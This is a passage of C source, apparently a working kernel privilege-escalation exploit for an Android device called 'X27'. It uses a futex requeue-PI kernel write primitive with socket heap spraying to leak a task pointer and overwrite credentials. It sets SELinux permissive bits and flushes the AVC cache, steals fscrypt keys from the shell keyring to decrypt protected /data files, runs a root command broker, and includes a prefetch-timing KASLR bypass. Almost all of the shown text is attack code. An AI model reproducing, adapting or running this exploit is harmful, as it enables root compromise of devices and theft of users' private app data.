                   (unsigned long long)e[0], (unsigned long long)e[1],
                   (unsigned long long)e[6],
                   (unsigned)*(uint32_t *)(buf + S6D_EBM_OFF + 0x38));
            fflush(stdout);
        }
    }
    printf("[s6d] PERMISSIVE_MAP w1=%d w1b=%d w2=%d node=%#llx next=%#llx "
           "hibit=%#llx t=%llums\n", w1, w1b, w2, (unsigned long long)ebm,
           (unsigned long long)nxt, (unsigned long long)pd_hibit,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    /* behavioral check: shell lacks search on /dev/socket (EACCES while
     * enforcing); with permissive_map bit 1054 set both must succeed. */
    struct stat st;
    errno = 0;
    int sr = stat("/dev/socket/adbd", &st);
    int sre = errno;
    errno = 0;
    int ar = access("/dev/socket", X_OK);
    int are = errno;
    int perm_ok = (sr == 0 && ar == 0);
    printf("[s6d] PERM_CHECK stat(/dev/socket/adbd)=%d/%d access(/dev/socket,X_OK)=%d/%d -> %s\n",
           sr, sre, ar, are, perm_ok ? "PERMISSIVE_OK" : "PERMISSIVE_FAIL");
    fflush(stdout);
    free(buf);
    if (!(w1 && w1b && w2)) return 8;
    if (!perm_ok) return 9;
    return 0;
}

/* stage 6e: zero avc_cache.slots[hash(kernel,kernel,capability)] so that the
 * stale pre-permissive avc_entry for the capability class is dropped.  The
 * next kernel-domain capability check (T's setgroups probe in s7 keyprep)
 * recomputes the decision with permissive_map bit 679 set and re-caches a
 * permissive entry which then also allows dac_override/dac_read_search. */
static int s6e_flush_avc_cap(uint64_t S) {
    uint32_t h = S6E_CAP_HASH;
    uint64_t slot = X27_AVC_SLOTS + g_s6_slide + (uint64_t)h * 8;
    printf("[s6e] AVC flush cap hash=%u slot=%#llx (pid-src sid=%u capability tclass=%u) "
           "t=%llums\n", h, (unsigned long long)slot,
           (unsigned)X27_INIT_SID_KERNEL, (unsigned)X27_SECCLASS_CAPABILITY,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    int rc = s6_do_round(S, S6E_LOCK_SLOT, slot - 8, 0, 0, 0, 0, NULL);
    printf("[s6e] AVC_FLUSH slot=%#llx rc=%d t=%llums\n",
           (unsigned long long)slot, rc,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    return rc;
}

/* main-side broker client: write command mailbox, wait for ghost_out */
static int bk_send_cmd(const char *cmd, char *out, size_t outsz, int timeout_ms) {
    unlink(BK_OUT_PATH);
    int fd = open(BK_CMD_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
    if (fd < 0) {
        if (outsz) snprintf(out, outsz, "ERR open_cmd errno=%d", errno);
        return -1;
    }
    if (write(fd, cmd, strlen(cmd)) < 0) {}
    close(fd);
    int waited = 0;
    while (waited < timeout_ms) {
        fd = open(BK_OUT_PATH, O_RDONLY | O_CLOEXEC);
        if (fd >= 0) {
            ssize_t n = 0;
            if (outsz > 1) n = read(fd, out, outsz - 1);
            close(fd);
            if (n > 0) {
                out[n] = 0;
                return (int)n;
            }
        }
        usleep(2000);
        waited += 2;
    }
    if (outsz) snprintf(out, outsz, "ERR timeout");
    return -2;
}

/* stage 7 main side: collect shell session keyring -> T keyprep (creates K2,
 * describes children) -> main SEARCH/LINK shell keys into K2 -> T verify /data. */
static int s7_stage(void) {
    printf("[s7] start t=%llums\n", (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    errno = 0;
    long sess = syscall(__NR_keyctl, 0 /*GET_KEYRING_ID*/, -3, 0, 0, 0);
    int se = errno;
    g_s7_n = 0;
    long rn = -1;
    if (sess >= 0) {
        int32_t ids[S7_MAX_KEY];
        memset(ids, 0, sizeof ids);
        errno = 0;
        rn = syscall(__NR_keyctl, 11 /*READ*/, sess, (long)ids, sizeof ids, 0);
        if (rn > 0 && (rn % 4) == 0) {
            int n = (int)(rn / 4);
            if (n > S7_MAX_KEY) n = S7_MAX_KEY;
            g_s7_n = n;
            for (int i = 0; i < n; i++) g_s7_ser[i] = ids[i];
        }
    }
    printf("[s7] shell sess=%ld/%d read=%ld n=%d\n", sess, se, rn, (int)g_s7_n);
    fflush(stdout);
    if (sess >= 0) {
        char d[192];
        memset(d, 0, sizeof d);
        errno = 0;
        long dr = syscall(__NR_keyctl, 6 /*DESCRIBE*/, sess, (long)d,
                          sizeof(d) - 1, 0);
        int dre = errno;
        printf("[s7] shell _ses describe=%ld/%d '%s'\n", dr, dre,
               dr >= 0 ? d : "");
        fflush(stdout);
        int n = g_s7_n;
        for (int i = 0; i < n; i++) {
            memset(d, 0, sizeof d);
            errno = 0;
            long dr2 = syscall(__NR_keyctl, 6, (long)g_s7_ser[i], (long)d,
                               sizeof(d) - 1, 0);
            int dre2 = errno;
            printf("[s7] shell child[%d] ser=%d describe=%ld/%d '%s'\n",
                   i, g_s7_ser[i], dr2, dre2, dr2 >= 0 ? d : "");
        }
        fflush(stdout);
    }
    /* 1) T: baseline probes, JOIN_SESSION_KEYRING -> K2, SETPERM, DESCRIBE */
    __atomic_store_n(&g_s7_cmd, 1, __ATOMIC_RELEASE);
    int i;
    for (i = 0; i < 5000 && !__atomic_load_n(&g_s7_prep_done, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s7_prep_done, __ATOMIC_ACQUIRE)) {
        printf("[s7] T keyprep TIMEOUT\n");
        fflush(stdout);
        return 1;
    }
    int k2 = __atomic_load_n(&g_s7_k2, __ATOMIC_ACQUIRE);
    int n = g_s7_n;
    printf("[s7] T keyprep done k2=%d pre:", k2);
    for (i = 0; i < 3; i++)
        printf(" [%d]%d/%d/%d", i, g_s7_pre[i].ret, g_s7_pre[i].err,
               g_s7_pre[i].len);
    printf("\n");
    fflush(stdout);
    /* 2) main: enumerate shell session tree (session -> fscrypt keyring ->
     * logon keys) and pull EVERY key into K2, both as the keyring itself and
     * as direct children.  request_key() from T then sees the logon keys at
     * the top level of its session keyring even if nested search is skipped. */
    int any_link = 0;
    int tn = 0;
    for (int k = 0; k < g_s7_n && tn < S7_MAX_TREE; k++) {
        g_s7_tree_ser[tn] = g_s7_ser[k];
        g_s7_tree_lvl[tn] = 0;
        tn++;
    }
    for (int k = 0; k < g_s7_n && tn < S7_MAX_TREE; k++) {
        char d[192], ty[32], ds[128];
        memset(d, 0, sizeof d);
        long dr = syscall(__NR_keyctl, 6 /*DESCRIBE*/, (long)g_s7_ser[k],
                          (long)d, sizeof(d) - 1, 0);
        if (dr < 0) continue;
        s7_parse_describe(d, ty, sizeof ty, ds, sizeof ds);
        if (strcmp(ty, "keyring") != 0) continue;
        int32_t ids[S7_MAX_KEY];
        memset(ids, 0, sizeof ids);
        long r2 = syscall(__NR_keyctl, 11 /*READ*/, (long)g_s7_ser[k],
                          (long)ids, sizeof ids, 0);
        if (r2 > 0 && (r2 % 4) == 0) {
            int c2 = (int)(r2 / 4);
            if (c2 > S7_MAX_KEY) c2 = S7_MAX_KEY;
            for (int j = 0; j < c2 && tn < S7_MAX_TREE; j++) {
                g_s7_tree_ser[tn] = ids[j];
                g_s7_tree_lvl[tn] = 1;
                tn++;
            }
        }
    }
    g_s7_ntree = tn;
    printf("[s7] shell tree n=%d:", tn);
    for (int t = 0; t < tn; t++)
        printf(" %d(l%d)", g_s7_tree_ser[t], g_s7_tree_lvl[t]);
    printf("\n");
    for (int t = 0; t < tn; t++) {
        char d[192], ty[32], ds[128];
        memset(d, 0, sizeof d);
        errno = 0;
        long dr = syscall(__NR_keyctl, 6 /*DESCRIBE*/, (long)g_s7_tree_ser[t],
                          (long)d, sizeof(d) - 1, 0);
        int dre = errno;
        ty[0] = 0;
        ds[0] = 0;
        if (dr >= 0) s7_parse_describe(d, ty, sizeof ty, ds, sizeof ds);
        printf("[s7] tree[%d] ser=%d lvl=%d describe=%ld/%d type='%s' desc='%s'\n",
               t, g_s7_tree_ser[t], g_s7_tree_lvl[t], dr, dre, ty, ds);
        if (k2 <= 0) continue;
        static const int specs[3] = { -3, -5, -4 };
        for (int s = 0; s < 3; s++) {
            errno = 0;
            long sr = syscall(__NR_keyctl, 10 /*SEARCH*/, specs[s],
                              (long)ty, (long)ds, k2);
            int sre = errno;
            g_s7_tree_sr[t][s] = (int)sr;
            g_s7_tree_sre[t][s] = (sr < 0) ? sre : 0;
            printf("[s7]   SEARCH spec=%d type='%s' desc='%s' ->k2 r=%ld/%d\n",
                   specs[s], ty, ds, sr, sr < 0 ? sre : 0);
            if (sr >= 0) any_link = 1;
        }
        errno = 0;
        long lr = syscall(__NR_keyctl, 8 /*LINK*/, (long)g_s7_tree_ser[t], k2,
                          0, 0);
        int lre = errno;
        g_s7_tree_lr[t] = (int)lr;
        g_s7_tree_lre[t] = (lr < 0) ? lre : 0;
        printf("[s7]   LINK ser=%d -> k2=%d r=%ld/%d\n",
               g_s7_tree_ser[t], k2, lr, lr < 0 ? lre : 0);
        if (lr >= 0) any_link = 1;
    }
    fflush(stdout);
    usleep(300000); /* let keyring links become visible to request_key */
    /* 3) T: verify creds + keyring children + /data probes */
    __atomic_store_n(&g_s7_cmd, 2, __ATOMIC_RELEASE);
    for (i = 0; i < 5000 && !__atomic_load_n(&g_s7_verify_done, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s7_verify_done, __ATOMIC_ACQUIRE)) {
        printf("[s7] T verify TIMEOUT\n");
        fflush(stdout);
        return 2;
    }
    printf("[s7] T verify uid=%d euid=%d gid=%d fsuid=%d capeff=%08x%08x "
           "setuid0=%d/%d sg2=%d/%d ctx='%s' sess=%d readn=%d childn=%d\n",
           g_s7_uid, g_s7_euid, g_s7_gid, g_s7_fsuid,
           (unsigned)g_s7_capeff1, (unsigned)g_s7_capeff0,
           g_s7_suid_ret, g_s7_suid_err, g_s7_sg_ret[2], g_s7_sg_err[2],
           g_s7_ctx, g_s7_t_sess, g_s7_t_read_n, g_s7_t_childn);
    printf("[s7] T tsearch ring=%d/%d logon[bf99]=%d/%d [8030]=%d/%d "
           "[9bb6]=%d/%d reqkey=%d/%d\n",
           g_s7_t_search[3], g_s7_t_search_err[3],
           g_s7_t_search[0], g_s7_t_search_err[0],
           g_s7_t_search[1], g_s7_t_search_err[1],
           g_s7_t_search[2], g_s7_t_search_err[2],
           g_s7_rq, g_s7_rq_err);
    for (int p = 0; p < 3; p++) {
        struct s7_probe_res *a = &g_s7_pre[p], *b = &g_s7_post[p];
        printf("[s7] probe[%d] %s pre=%d/%d/%d post=%d/%d/%d\n", p,
               g_s7_paths[p], a->ret, a->err, a->len, b->ret, b->err, b->len);
        if (b->ret == 0 && b->len > 0) {
            int pl = b->len;
            if (pl > (int)sizeof(b->buf)) pl = (int)sizeof(b->buf);
            printf("[s7]   post: '%.*s'\n", pl > 96 ? 96 : pl, b->buf);
        }
    }
    fflush(stdout);
    printf("[s7] CE pre path='%s' ret=%d/%d len=%d plain=%d | "
           "post path='%s' ret=%d/%d len=%d plain=%d hex=%s\n",
           g_s7_ce_pre_path, g_s7_ce_pre.ret, g_s7_ce_pre.err,
           g_s7_ce_pre.len, g_s7_ce_pre_plain, g_s7_ce_post_path,
           g_s7_ce_post.ret, g_s7_ce_post.err, g_s7_ce_post.len,
           g_s7_ce_post_plain, g_s7_ce_post.buf);
    fflush(stdout);
    int key_ok = (k2 > 0 && any_link && g_s7_t_childn > 0 &&
                  g_s7_uid == 0 && g_s7_euid == 0);
    /* real proof: a CE file under /data/data decrypts to plaintext in T after
     * the fscrypt keys were linked into T's session keyring */
    int ce_ok = (g_s7_ce_post.ret == 0 && g_s7_ce_post.len > 0 &&
                 g_s7_ce_post_plain);
    int fs_ok = ce_ok;
    printf("[s7] KEYRING_%s (k2=%d links=%d tchild=%d) FS_%s "
           "(CE pre=%d/%d/%d post=%d/%d/%d plain=%d) "
           "pkg pre=%d/%d/%d post=%d/%d/%d data pre=%d/%d post=%d/%d/%d "
           "vold pre=%d/%d post=%d/%d t=%llums\n",
           key_ok ? "OK" : "FAIL", k2, any_link, g_s7_t_childn,
           fs_ok ? "OK" : "FAIL",
           g_s7_ce_pre.ret, g_s7_ce_pre.err, g_s7_ce_pre.len,
           g_s7_ce_post.ret, g_s7_ce_post.err, g_s7_ce_post.len,
           g_s7_ce_post_plain,
           g_s7_pre[0].ret, g_s7_pre[0].err, g_s7_pre[0].len,
           g_s7_post[0].ret, g_s7_post[0].err, g_s7_post[0].len,
           g_s7_pre[1].ret, g_s7_pre[1].err,
           g_s7_post[1].ret, g_s7_post[1].err, g_s7_post[1].len,
           g_s7_pre[2].ret, g_s7_pre[2].err,
           g_s7_post[2].ret, g_s7_post[2].err,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    if (!key_ok) return 3;
    if (!fs_ok) return 4;
    /* stage 8 self-test: drive T's root broker through the file mailbox */
    {
        static char ob[8192];
        int n;
        n = bk_send_cmd("id\n", ob, sizeof ob, 2000);
        printf("[bk] selftest id n=%d: %s", n, n > 0 ? ob : "");
        if (n <= 0) printf("\n");
        n = bk_send_cmd("ls /data/data\n", ob, sizeof ob, 2000);
        printf("[bk] selftest ls /data/data n=%d:\n%.600s\n", n, n > 0 ? ob : "");
        n = bk_send_cmd("ctest\n", ob, sizeof ob, 4000);
        printf("[bk] selftest ctest n=%d:\n%.2600s\n", n, n > 0 ? ob : "");
        n = bk_send_cmd("probe\n", ob, sizeof ob, 2000);
        printf("[bk] selftest probe n=%d:\n%.1200s\n", n, n > 0 ? ob : "");
        n = bk_send_cmd("forktest\n", ob, sizeof ob, 2000);
        printf("[bk] selftest forktest n=%d: %s", n, n > 0 ? ob : "");
        if (n <= 0) printf("\n");
        n = bk_send_cmd("exectest\n", ob, sizeof ob, 2000);
        printf("[bk] selftest exectest n=%d: %s", n, n > 0 ? ob : "");
        if (n <= 0) printf("\n");
        usleep(500000);
        n = bk_send_cmd("cat /data/local/tmp/exec_child.txt\n", ob, sizeof ob,
                        2000);
        printf("[bk] exectest child output n=%d: %s\n", n, n > 0 ? ob : "");
        n = bk_send_cmd("cat /data/local/tmp/fork_child.txt\n", ob, sizeof ob,
                        2000);
        printf("[bk] forktest child output n=%d: %s\n", n, n > 0 ? ob : "");
        /* exec lifecycle: child exits when done, T reaps it (no parks) */
        n = bk_send_cmd("exec echo SELFTEST_EXEC_OK; id -u\n", ob, sizeof ob,
                        2000);
        printf("[bk] selftest exec n=%d: %s", n, n > 0 ? ob : "");
        if (n <= 0) printf("\n");
        usleep(600000);
        n = bk_send_cmd("cat /data/local/tmp/ghost_tmp\n", ob, sizeof ob, 2000);
        printf("[bk] selftest exec out n=%d: %s", n, n > 0 ? ob : "");
        if (n <= 0) printf("\n");
        n = bk_send_cmd("ps\n", ob, sizeof ob, 2000);
        printf("[bk] selftest ps n=%d:\n%.1500s\n", n, n > 0 ? ob : "");
        fflush(stdout);
    }
    return 0;
}

static int s6_task_leak(uint64_t S, uint64_t combo_waiter) {
    if (!combo_waiter) {
        printf("[s6l] no combo waiter address\n");
        return 1;
    }
    uint64_t slotB = combo_waiter + 0x30;    /* waiter->task (current) */
    uint64_t bid = X27_BOOTID_DATA + g_s6_slide;
    printf("[s6l] carrier: round0 waiter=%#llx task_slot=%#llx bid=%#llx t=%llums\n",
           (unsigned long long)combo_waiter, (unsigned long long)slotB,
           (unsigned long long)bid, (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    g_s6_cwait = g_s6_ctarget = g_s6_cchain = 0;
    g_s3_pwait = &g_s6_cwait;
    g_s3_ptarget = &g_s6_ctarget;
    g_s3_pchain = &g_s6_cchain;
    g_s3_t_ready = 0;
    g_s3_f_started = 0;
    g_s3_t_waiting = 0;
    g_s3_stamped = 1;      /* trigger thread not used in carrier phase */
    __atomic_store_n(&g_s6_carrier_done, 0, __ATOMIC_RELEASE);
    __atomic_store_n(&g_s6_carrier_err, 0, __ATOMIC_RELEASE);
    __atomic_store_n(&g_s6_carrier_cmd, 0, __ATOMIC_RELEASE);
    pthread_t th_f2;
    if (pthread_create(&th_f2, NULL, s3_owner_fn, NULL)) {
        printf("[s6l] pthread F2 failed\n");
        return 2;
    }
    usleep(20000);
    __atomic_store_n(&g_s6_carrier_cmd, 1, __ATOMIC_RELEASE);
    int i;
    for (i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE)) {
        printf("[s6l] carrier T not ready\n");
        return 3;
    }
    for (i = 0; i < 3000 && !__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE)) {
        printf("[s6l] carrier F2 not started\n");
        return 3;
    }
    for (i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_waiting, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_t_waiting, __ATOMIC_ACQUIRE)) {
        printf("[s6l] carrier T not waiting\n");
        return 3;
    }
    usleep(20000);
    errno = 0;
    long rr = futex6(&g_s6_cwait, 12 /*CMP_REQUEUE_PI*/ | FUTEX_PRIVATE_FLAG,
                     1, (void *)1, &g_s6_ctarget, 0);
    int rre = errno;
    printf("[s6l] carrier CMP ret=%ld errno=%d err=%d done=%d t=%llums\n",
           rr, rre, __atomic_load_n(&g_s6_carrier_err, __ATOMIC_ACQUIRE),
           __atomic_load_n(&g_s6_carrier_done, __ATOMIC_ACQUIRE),
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    usleep(20000);
    /* left-variant round: *(boot_id.data) = slotB, side write at slotB+8 */
    int rc = s6_do_round(S, s6_slots[3], slotB, 0, bid, 0, 0, NULL);
    if (rc) {
        printf("[s6l] leak round failed rc=%d\n", rc);
        return rc;
    }
    uint8_t raw[16];
    if (s6_read_bootid(raw)) {
        printf("[s6l] read boot_id failed\n");
        return 4;
    }
    uint64_t task = s6_le64(raw);
    uint64_t hi = s6_le64(raw + 8);
    printf("[s6l] boot_id raw: task=%#llx side=%#llx (want side=%#llx)\n",
           (unsigned long long)task, (unsigned long long)hi,
           (unsigned long long)bid);
    if (!(task > 0xFFFFFF8000000000ULL)) {
        printf("[s6l] TASK_LEAK_FAIL (not a kernel pointer)\n");
        fflush(stdout);
        return 5;
    }
    g_s6_task = task;
    printf("[s6l] TASK_LEAK_OK task=%#llx cred=%#llx real_cred=%#llx "
           "carrier_done=%d t=%llums\n",
           (unsigned long long)task,
           (unsigned long long)(task + X27_TASK_CRED_OFF),
           (unsigned long long)(task + X27_TASK_REAL_CRED_OFF),
           __atomic_load_n(&g_s6_carrier_done, __ATOMIC_ACQUIRE),
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    return s6_cred_stage(S, task);
}

static int stage6_root(uint64_t S) {
    printf("[s6] start S=%#llx verify=%d leak=%d t=%llums\n",
           (unsigned long long)S, g_verify_s, g_root_leak,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    int rc = s6_oracle(S);
    if (rc) {
        printf("[s6] oracle failed rc=%d\n", rc);
        fflush(stdout);
        return rc;
    }
    rc = s6_test_writes(S, g_root_leak ? 1 : 0);
    if (rc) {
        printf("[s6] write tests failed rc=%d\n", rc);
        fflush(stdout);
        return rc;
    }
    printf("[s6] WRITE_PRIM_OK slide=%#llx t=%llums\n",
           (unsigned long long)g_s6_slide,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    if (g_root_leak) {
        rc = s6_task_leak(S, g_s6_combo_waiter);
        printf("[s6] cred stage rc=%d task=%#llx t=%llums\n", rc,
               (unsigned long long)g_s6_task,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        if (rc) return rc;
        rc = s6d_stage(S);
        printf("[s6d] stage rc=%d t=%llums\n", rc,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        if (rc) return rc;
        rc = s6e_flush_avc_cap(S);
        printf("[s6e] stage rc=%d t=%llums\n", rc,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        if (rc) return rc;
        rc = s7_stage();
        printf("[s7] stage rc=%d t=%llums\n", rc,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        if (rc) return rc;
    }
    return 0;
}

static void build_payload(uint8_t *pg, uint64_t S) {
    if (g_root_mode) { s6_build_payload(pg, S); return; }
    if (g_marker) { s3_build_payload(pg, S); return; }
    if (g_oracle) { s3o_build_payload(pg, S); return; }
    memset(pg, 0, SPRAY_LEN);
    *(uint64_t *)(pg + RC_MAGIC_OFF) = RC_MAGIC_VAL;
    *(uint64_t *)(pg + RC_MAGIC_OFF + 8) = S;
    *(uint32_t *)(pg + RC_IDX_OFF) = 0xffffffffu;
}

/* MSG_PEEK readback baseline: verify every queued dgram still carries the
 * exact payload we sent (magic, S, per-send index, zero elsewhere) with no
 * kernel-side byte change.  Stage 3 detects the kernel write into page S by
 * diffing this same readback (which socket changed -> that socket sits on S). */
static void peek_scan(uint64_t S) {
    uint8_t *buf = malloc(SPRAY_LEN);
    uint8_t *exp = malloc(SPRAY_LEN);
    if (!buf || !exp) { free(buf); free(exp); return; }
    int ok = 0, mod = 0, empty = 0, shown = 0;
    int idx_lo = -1, idx_hi = -1;
    for (int i = 0; i < g_burst_socks; i++) {
        ssize_t r = recv(g_bv[i][1], buf, SPRAY_LEN, MSG_PEEK | MSG_DONTWAIT);
        if (r != (ssize_t)SPRAY_LEN) { empty++; continue; }
        uint32_t idx = *(uint32_t *)(buf + RC_IDX_OFF);
        build_payload(exp, S);
        *(uint32_t *)(exp + RC_IDX_OFF) = idx;
        int diff = 0, first = -1;
        for (int k = 0; k < SPRAY_LEN; k++)
            if (buf[k] != exp[k]) { diff++; if (first < 0) first = k; }
        if (diff == 0) {
            ok++;
            if (idx_lo < 0 || (int)idx < idx_lo) idx_lo = (int)idx;
            if ((int)idx > idx_hi) idx_hi = (int)idx;
        } else {
            mod++;
            if (shown++ < 12)
                printf("[rc] peek burst[%d] idx=%u diff=%d first=%#x magic=%#llx S=%#llx\n",
                       i, idx, diff, first,
                       (unsigned long long)*(uint64_t *)(buf + RC_MAGIC_OFF),
                       (unsigned long long)*(uint64_t *)(buf + RC_MAGIC_OFF + 8));
        }
    }
    int sok = 0, sbad = 0;
    for (int i = 0; i < g_spray_socks; i++) {
        ssize_t r = recv(g_sv[i][1], buf, SPRAY_LEN, MSG_PEEK | MSG_DONTWAIT);
        if (r != (ssize_t)SPRAY_LEN) continue;
        if (*(uint64_t *)(buf + RC_MAGIC_OFF) == RC_MAGIC_VAL &&
            *(uint64_t *)(buf + RC_MAGIC_OFF + 8) == S) sok++;
        else sbad++;
    }
    printf("[rc] peek burst ok=%d modified=%d empty=%d idx=[%d..%d] sprayhead ok=%d bad=%d t=%llums\n",
           ok, mod, empty, idx_lo, idx_hi, sok, sbad,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    free(buf); free(exp);
}

/* Consume every queued dgram: frees the kmalloc-4096 skb data pages back to
 * the allocator.  If S was taken by a dgram page, S's slab is freed again
 * and the following mm batch should hit S once more. */
static int drain_all(void) {
    uint8_t *buf = malloc(SPRAY_LEN);
    if (!buf) return 0;
    int n = 0;
    for (int i = 0; i < g_burst_socks; i++)
        while (recv(g_bv[i][1], buf, SPRAY_LEN, MSG_DONTWAIT) > 0) n++;
    for (int i = 0; i < g_spray_socks; i++)
        while (recv(g_sv[i][1], buf, SPRAY_LEN, MSG_DONTWAIT) > 0) n++;
    free(buf);
    return n;
}

static int run_batch(uint64_t S, const char *tag) {
    if (g_batch_step < 1) g_batch_step = 1;
    struct pshm *ps = mmap(NULL, (size_t)g_batch * sizeof(struct pshm),
                           PROT_READ | PROT_WRITE,
                           MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (ps == MAP_FAILED) { printf("[rc] %s mmap failed\n", tag); return -1; }
    memset(ps, 0, (size_t)g_batch * sizeof(struct pshm));
    pid_t *pp = calloc((size_t)g_batch, sizeof(pid_t));
    if (!pp) { munmap(ps, (size_t)g_batch * sizeof(struct pshm)); return -1; }
    int nf = 0;
    int cpus[16], ncpu = get_online_cpus(cpus, 16);
    if (!g_batch_spread) { ncpu = 1; cpus[0] = g_parent_cpu; }
    for (int i = 0; i < g_batch; i++) {
        int c = cpus[i % ncpu];
        ps[i].cpu = c;
        pin_cpu(c);
        pid_t p = fork();
        if (p == 0) { probe_child(&ps[i]); _exit(0); }
        if (p < 0) { printf("[rc] %s fork failed at %d errno=%d\n", tag, i, errno); break; }
        pp[i] = p;
        nf++;
    }
    pin_cpu(g_parent_cpu);
    printf("[rc] %s forked=%d t=%llums\n", tag, nf,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    int hits = 0, tested = 0;
    uint64_t g_max1 = 0, g_max2 = 0;
    for (int i = 0; i < nf; i += g_batch_step) {
        __atomic_store_n(&ps[i].cmd, 1, __ATOMIC_RELEASE);
        kill(pp[i], SIGUSR1);
        int w = 0;
        while (!__atomic_load_n(&ps[i].ready, __ATOMIC_ACQUIRE) && w++ < 3000)
            usleep(1000);
        if (!__atomic_load_n(&ps[i].ready, __ATOMIC_ACQUIRE)) {
            printf("[rc] %s idx=%d not ready\n", tag, i);
            continue;
        }
        int hitj = -1;
        uint64_t fast = 0, m1 = 0, m2 = 0;
        int hit = helper_oracle(S, &hitj, &fast, &m1, &m2);
        tested++;
        if (ps[i].made != g_oracle_threads || m1 > 5000 || m2 > 5000)
            printf("[rc] %s idx=%d made=%d fast=%llu max1=%llu max2=%llu hit=%d j=%d\n",
                   tag, i, ps[i].made, (unsigned long long)fast,
                   (unsigned long long)m1, (unsigned long long)m2, hit, hitj);
        if (m1 > g_max1) g_max1 = m1;
        if (m2 > g_max2) g_max2 = m2;
        if (hit) {
            hits++;
            printf("[rc] %s HIT idx=%d cpu=%d j=%d fast=%llu max1=%llu max2=%llu t=%llums\n",
                   tag, i, ps[i].cpu, hitj, (unsigned long long)fast,
                   (unsigned long long)m1, (unsigned long long)m2,
                   (unsigned long long)(now_ms() - g_t0));
            fflush(stdout);
        }
        __atomic_store_n(&ps[i].done, 1, __ATOMIC_RELEASE);
    }
    printf("[rc] %s done tested=%d hits=%d max1=%llu max2=%llu t=%llums\n",
           tag, tested, hits, (unsigned long long)g_max1,
           (unsigned long long)g_max2, (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    for (int i = 0; i < nf; i++) __atomic_store_n(&ps[i].done, 1, __ATOMIC_RELEASE);
    for (int i = 0; i < nf; i++) if (pp[i] > 0) kill(pp[i], SIGKILL);
    for (int i = 0; i < nf; i++) if (pp[i] > 0) waitpid(pp[i], NULL, 0);
    free(pp);
    munmap(ps, (size_t)g_batch * sizeof(struct pshm));
    return hits;
}

/* ---- C route gate: prefetch-timing KASLR slide probe (read-only) ----
 * X27 KASLR (disasm kaslr_early_init): slide = (seed & 0x1fffe00000),
 * i.e. 2MB-aligned k*0x200000, k in [0, 65535]  => runtime _head is
 * 0xffffff8008080000 + slide.  perf_event_open is EACCES here, so test
 * whether EL0 prfm timing can tell mapped from unmapped kernel VAs.
 * Nothing here writes kernel memory or touches any fd.
 * -------------------------------------------------------------------- */
static int g_kaslr_probe = 0;
static int g_kp_reps = 16;
static int g_kp_win = 8;

#ifdef __aarch64__
static inline uint32_t kp_prfm1(uint64_t addr) {
    uint64_t t0, t1;
    __asm__ volatile(
        "isb\n\tmrs %0, cntvct_el0\n\tisb\n\t"
        "prfm pldl1keep, [%2]\n\t"
        "isb\n\tmrs %1, cntvct_el0\n\tisb"
        : "=&r"(t0), "=&r"(t1) : "r"(addr) : "memory");
    return (uint32_t)(t1 - t0);
}
static inline uint32_t kp_prfm8(uint64_t addr) {
    uint64_t t0, t1;
    __asm__ volatile(
        "isb\n\tmrs %0, cntvct_el0\n\tisb\n\t"
        "prfm pldl1keep, [%2]\n\tprfm pldl1keep, [%2]\n\t"
        "prfm pldl1keep, [%2]\n\tprfm pldl1keep, [%2]\n\t"
        "prfm pldl1keep, [%2]\n\tprfm pldl1keep, [%2]\n\t"
        "prfm pldl1keep, [%2]\n\tprfm pldl1keep, [%2]\n\t"
        "isb\n\tmrs %1, cntvct_el0\n\tisb"
        : "=&r"(t0), "=&r"(t1) : "r"(addr) : "memory");
    return (uint32_t)(t1 - t0);
}
#else
static inline uint32_t kp_prfm1(uint64_t addr) { (void)addr; return 0; }
static inline uint32_t kp_prfm8(uint64_t addr) { (void)addr; return 0; }
#endif

static uint32_t kp_score(uint64_t addr, int reps, int mode) {
    uint32_t v[64];
    if (reps < 4) reps = 4;
    if (reps > 64) reps = 64;
    for (int i = 0; i < reps; i++)
        v[i] = mode ? kp_prfm8(addr) : kp_prfm1(addr);
    for (int i = 1; i < reps; i++) {
        uint32_t key = v[i];
        int j = i - 1;
        while (j >= 0 && v[j] > key) { v[j + 1] = v[j]; j--; }
        v[j + 1] = key;
    }
    int k = reps / 4;
    if (k < 1) k = 1;
    uint64_t s = 0;
    for (int i = 0; i < k; i++) s += v[i];
    return (uint32_t)(s / (uint64_t)k);
}

struct kp_ent { uint32_t sc; uint32_t idx; };

static void kp_top_add(struct kp_ent *top, int k, int *cnt, uint32_t idx, uint32_t sc, int low) {
    if (k <= 0) return;
    if (*cnt < k) {
        int p = (*cnt)++;
        top[p].idx = idx; top[p].sc = sc;
        while (p > 0 && ((low && top[p].sc < top[p - 1].sc) || (!low && top[p].sc > top[p - 1].sc))) {
            struct kp_ent t = top[p]; top[p] = top[p - 1]; top[p - 1] = t; p--;
        }
    } else {
        int last = k - 1;
        if ((low && sc < top[last].sc) || (!low && sc > top[last].sc)) {
            top[last].idx = idx; top[last].sc = sc;
            int p = last;
